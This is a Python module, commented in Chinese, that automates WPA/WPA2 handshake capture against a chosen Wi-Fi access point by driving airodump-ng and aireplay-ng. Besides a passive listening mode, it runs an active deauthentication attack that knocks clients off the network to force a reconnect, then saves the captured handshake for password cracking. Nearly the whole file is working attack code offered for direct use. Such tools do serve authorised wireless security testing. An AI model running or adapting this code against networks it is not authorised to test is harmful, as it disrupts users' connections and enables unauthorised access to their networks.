"""
handshake_captor.py - WPA/WPA2 握手包捕获模块
支持: 被动监听 + 主动 Deauth 攻击
依赖: aircrack-ng (airodump-ng, aireplay-ng)
"""

import subprocess
import threading
import time
import os
import sys
import re
from typing import Optional, Callable
from dataclasses import dataclass
from enum import Enum

# Windows 编码兼容
_POPEN_KWARGS = {
    "encoding": "utf-8",
    "errors": "replace",
}
if sys.platform == "win32":
    _POPEN_KWARGS["creationflags"] = subprocess.CREATE_NO_WINDOW


class CaptureStatus(Enum):
    IDLE = "idle"
    SCANNING = "scanning"
    WAITING = "waiting"         # 等待握手
    DEAUTHING = "deauthing"     # 正在发送 deauth
    HANDSHAKE = "handshake"     # 检测到握手包
    SUCCESS = "success"
    FAILED = "failed"
    STOPPED = "stopped"


@dataclass
class CaptureResult:
    """捕获结果"""
    success: bool
    cap_file: str = ""          # 捕获的 .cap 文件路径
    bssid: str = ""
    ssid: str = ""
    station_mac: str = ""       # 客户端 MAC
    handshake_count: int = 0    # 握手包数量
    error_message: str = ""


class HandshakeCaptor:
    """握手包捕获器"""

    def __init__(self, log_callback: Optional[Callable[[str], None]] = None):
        self.log = log_callback or print
        self._airodump_proc: Optional[subprocess.Popen] = None
        self._aireplay_proc: Optional[subprocess.Popen] = None
        self._monitor_thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()
        self._status = CaptureStatus.IDLE
        self._output_dir = ""
        self._output_prefix = ""

        # 回调
        self.on_status_change: Optional[Callable[[CaptureStatus, str], None]] = None
        self.on_handshake_detected: Optional[Callable[[str, str], None]] = None

    @property
    def status(self) -> CaptureStatus:
        return self._status

    def _set_status(self, status: CaptureStatus, detail: str = ""):
        self._status = status
        self._log(f"[{status.value}] {detail}")
        if self.on_status_change:
            self.on_status_change(status, detail)

    # ──────────────────────────────
    #  被动监听捕获
    # ──────────────────────────────

    def start_passive_capture(
        self,
        iface: str,
        bssid: str,
        channel: int,
        ssid: str = "",
        output_dir: str = "",
        timeout: int = 120
    ) -> bool:
        """
        启动被动监听捕获握手包
        - iface: Monitor 模式网卡
        - bssid: 目标 AP 的 BSSID
        - channel: AP 所在信道
        - ssid: AP 名称
        - output_dir: 输出目录
        - timeout: 超时秒数
        """
        if self._airodump_proc and self._airodump_proc.poll() is None:
            self._log("⚠ 已有捕获在运行")
            return False

        self._stop_event.clear()
        self._output_dir = output_dir or os.path.join(os.path.dirname(__file__), "captures")
        os.makedirs(self._output_dir, exist_ok=True)

        timestamp = time.strftime("%Y%m%d_%H%M%S")
        safe_ssid = re.sub(r'[<>:"/\\|?*]', '_', ssid) if ssid else bssid.replace(":", "")
        self._output_prefix = os.path.join(self._output_dir, f"handshake_{safe_ssid}_{timestamp}")

        self._set_status(CaptureStatus.SCANNING, f"锁定 {ssid or bssid} 信道 {channel}")

        # airodump-ng 锁定目标 AP
        cmd = [
            "airodump-ng",
            "-c", str(channel),
            "--bssid", bssid,
            "-w", self._output_prefix,
            "--output-format", "pcap,csv",
            iface
        ]

        self._monitor_thread = threading.Thread(
            target=self._passive_worker,
            args=(cmd, bssid, ssid, timeout),
            daemon=True
        )
        self._monitor_thread.start()
        return True

    def _passive_worker(self, cmd: list, bssid: str, ssid: str, timeout: int):
        """被动监听工作线程"""
        try:
            self._airodump_proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                bufsize=1,
                **_POPEN_KWARGS
            )

            self._set_status(CaptureStatus.WAITING, f"等待客户端连接到 {ssid or bssid}...")

            start_time = time.time()
            handshake_found = False

            for line in iter(self._airodump_proc.stdout.readline, ""):
                if self._stop_event.is_set():
                    break

                # 检测握手包标志
                # airodump-ng 输出中 "WPA handshake" 表示捕获成功
                if "WPA handshake" in line or "handshake" in line.lower():
                    if not handshake_found:
                        handshake_found = True
                        station_mac = self._extract_station_mac(line)
                        self._set_status(CaptureStatus.HANDSHAKE, f"🎉 检测到握手包! 客户端: {station_mac}")
                        if self.on_handshake_detected:
                            self.on_handshake_detected(bssid, station_mac)
                        # 继续运行几秒确保数据完整
                        time.sleep(3)
                        break

                # 超时检查
                elapsed = time.time() - start_time
                if elapsed > timeout:
                    self._log(f"⏰ 超时 ({timeout}秒)，未检测到握手包")
                    break

                # 每 10 秒更新状态
                if int(elapsed) % 10 == 0 and int(elapsed) > 0:
                    self._set_status(CaptureStatus.WAITING, f"等待中... ({int(elapsed)}s)")

            if handshake_found:
                cap_file = self._output_prefix + "-01.cap"
                if os.path.exists(cap_file):
                    size_kb = os.path.getsize(cap_file) / 1024
                    self._set_status(CaptureStatus.SUCCESS, f"✅ 握手包已保存: {os.path.basename(cap_file)} ({size_kb:.1f} KB)")
                else:
                    self._set_status(CaptureStatus.SUCCESS, "✅ 握手包捕获成功")
            else:
                self._set_status(CaptureStatus.FAILED, "未捕获到握手包，请重试或使用 Deauth 模式")

        except FileNotFoundError:
            self._set_status(CaptureStatus.FAILED, "aircrack-ng 未安装")
        except Exception as e:
            self._set_status(CaptureStatus.FAILED, str(e))

    # ──────────────────────────────
    #  主动 Deauth 捕获
    # ──────────────────────────────

    def start_deauth_capture(
        self,
        iface: str,
        bssid: str,
        channel: int,
        ssid: str = "",
        output_dir: str = "",
        deauth_count: int = 10,
        timeout: int = 60
    ) -> bool:
        """
        主动 Deauth 攻击捕获握手包
        发送解除认证帧强制客户端重连，快速捕获握手包
        """
        if self._airodump_proc and self._airodump_proc.poll() is None:
            self._log("⚠ 已有捕获在运行")
            return False

        self._stop_event.clear()
        self._output_dir = output_dir or os.path.join(os.path.dirname(__file__), "captures")
        os.makedirs(self._output_dir, exist_ok=True)

        timestamp = time.strftime("%Y%m%d_%H%M%S")
        safe_ssid = re.sub(r'[<>:"/\\|?*]', '_', ssid) if ssid else bssid.replace(":", "")
        self._output_prefix = os.path.join(self._output_dir, f"deauth_{safe_ssid}_{timestamp}")

        self._set_status(CaptureStatus.SCANNING, f"锁定 {ssid or bssid} 信道 {channel}，准备 Deauth")

        self._monitor_thread = threading.Thread(
            target=self._deauth_worker,
            args=(iface, bssid, channel, ssid, deauth_count, timeout),
            daemon=True
        )
        self._monitor_thread.start()
        return True

    def _deauth_worker(self, iface: str, bssid: str, channel: int, ssid: str, deauth_count: int, timeout: int):
        """Deauth 捕获工作线程"""
        try:
            # 步骤1: 启动 airodump-ng 监听
            dump_cmd = [
                "airodump-ng",
                "-c", str(channel),
                "--bssid", bssid,
                "-w", self._output_prefix,
                "--output-format", "pcap",
                iface
            ]

            self._airodump_proc = subprocess.Popen(
                dump_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                bufsize=1,
                **_POPEN_KWARGS
            )

            # 等待 airodump-ng 就绪
            time.sleep(2)
            self._set_status(CaptureStatus.WAITING, "airodump-ng 已就绪，准备发送 Deauth...")

            # 步骤2: 发送 Deauth 帧
            self._set_status(CaptureStatus.DEAUTHING, f"发送 {deauth_count} 个 Deauth 帧...")

            deauth_cmd = [
                "aireplay-ng",
                "-0", str(deauth_count),  # deauth 攻击
                "-a", bssid,              # AP BSSID
                iface
            ]

            self._aireplay_proc = subprocess.Popen(
                deauth_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                bufsize=1,
                **_POPEN_KWARGS
            )

            # 读取 aireplay-ng 输出
            deauth_sent = False
            for line in iter(self._aireplay_proc.stdout.readline, ""):
                if self._stop_event.is_set():
                    break
                self._log(f"   [Deauth] {line.strip()}")
                if "sending" in line.lower() or "sent" in line.lower():
                    deauth_sent = True

            self._aireplay_proc.wait(timeout=10)
            self._log(f"✅ Deauth 完成 ({deauth_count} 帧)")

            # 步骤3: 继续监听 airodump-ng 等待握手
            self._set_status(CaptureStatus.WAITING, "Deauth 已发送，等待客户端重连...")

            start_time = time.time()
            handshake_found = False

            for line in iter(self._airodump_proc.stdout.readline, ""):
                if self._stop_event.is_set():
                    break

                if "WPA handshake" in line or "handshake" in line.lower():
                    if not handshake_found:
                        handshake_found = True
                        station_mac = self._extract_station_mac(line)
                        self._set_status(CaptureStatus.HANDSHAKE, f"🎉 捕获到握手包! 客户端: {station_mac}")
                        if self.on_handshake_detected:
                            self.on_handshake_detected(bssid, station_mac)
                        time.sleep(3)
                        break

                if time.time() - start_time > timeout:
                    self._log(f"⏰ Deauth 后等待超时 ({timeout}秒)")
                    break

            if handshake_found:
                cap_file = self._output_prefix + "-01.cap"
                if os.path.exists(cap_file):
                    size_kb = os.path.getsize(cap_file) / 1024
                    self._set_status(CaptureStatus.SUCCESS, f"✅ 握手包已保存: {os.path.basename(cap_file)} ({size_kb:.1f} KB)")
                else:
                    self._set_status(CaptureStatus.SUCCESS, "✅ 握手包捕获成功")
            else:
                self._set_status(CaptureStatus.FAILED, "Deauth 后未捕获到握手包，目标可能没有连接客户端")

        except FileNotFoundError as e:
            self._set_status(CaptureStatus.FAILED, f"工具未安装: {e}")
        except Exception as e:
            self._set_status(CaptureStatus.FAILED, str(e))

    # ──────────────────────────────
    #  停止捕获
    # ──────────────────────────────

    def stop(self):
        """停止捕获"""
        self._stop_event.set()
        for proc in [self._airodump_proc, self._aireplay_proc]:
            if proc and proc.poll() is None:
                try:
                    proc.terminate()
                    proc.wait(timeout=5)
                except Exception:
                    try:
                        proc.kill()
                    except Exception:
                        pass
        self._set_status(CaptureStatus.STOPPED, "捕获已停止")

    # ──────────────────────────────
    #  工具方法
    # ──────────────────────────────

    def _extract_station_mac(self, line: str) -> str:
        """从输出行提取客户端 MAC"""
        match = re.search(r'([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', line)
        return match.group(0) if match else "Unknown"

    def get_capture_file(self) -> Optional[str]:
        """获取捕获文件路径"""
        if self._output_prefix:
            cap_file = self._output_prefix + "-01.cap"
            if os.path.exists(cap_file):
                return cap_file
        return None

    def _log(self, msg: str):
        self.log(msg)


# ──────────────────────────────
#  快速捕获函数
# ──────────────────────────────

def quick_capture(iface: str, bssid: str, channel: int, ssid: str = "", deauth: bool = True) -> CaptureResult:
    """
    快速捕获握手包（同步，适合命令行调用）
    """
    captor = HandshakeCaptor()
    event = threading.Event()
    result = CaptureResult(success=False)

    def on_status(status: CaptureStatus, detail: str):
        nonlocal result
        if status == CaptureStatus.SUCCESS:
            result.success = True
            result.cap_file = captor.get_capture_file() or ""
            result.bssid = bssid
            result.ssid = ssid
            event.set()
        elif status == CaptureStatus.FAILED:
            result.error_message = detail
            event.set()

    captor.on_status_change = on_status

    if deauth:
        captor.start_deauth_capture(iface, bssid, channel, ssid)
    else:
        captor.start_passive_capture(iface, bssid, channel, ssid)

    event.wait(timeout=120)
    captor.stop()
    return result


if __name__ == "__main__":
    print("Handshake Captor 模块加载成功")
    print("用法: from handshake_captor import HandshakeCaptor, quick_capture")
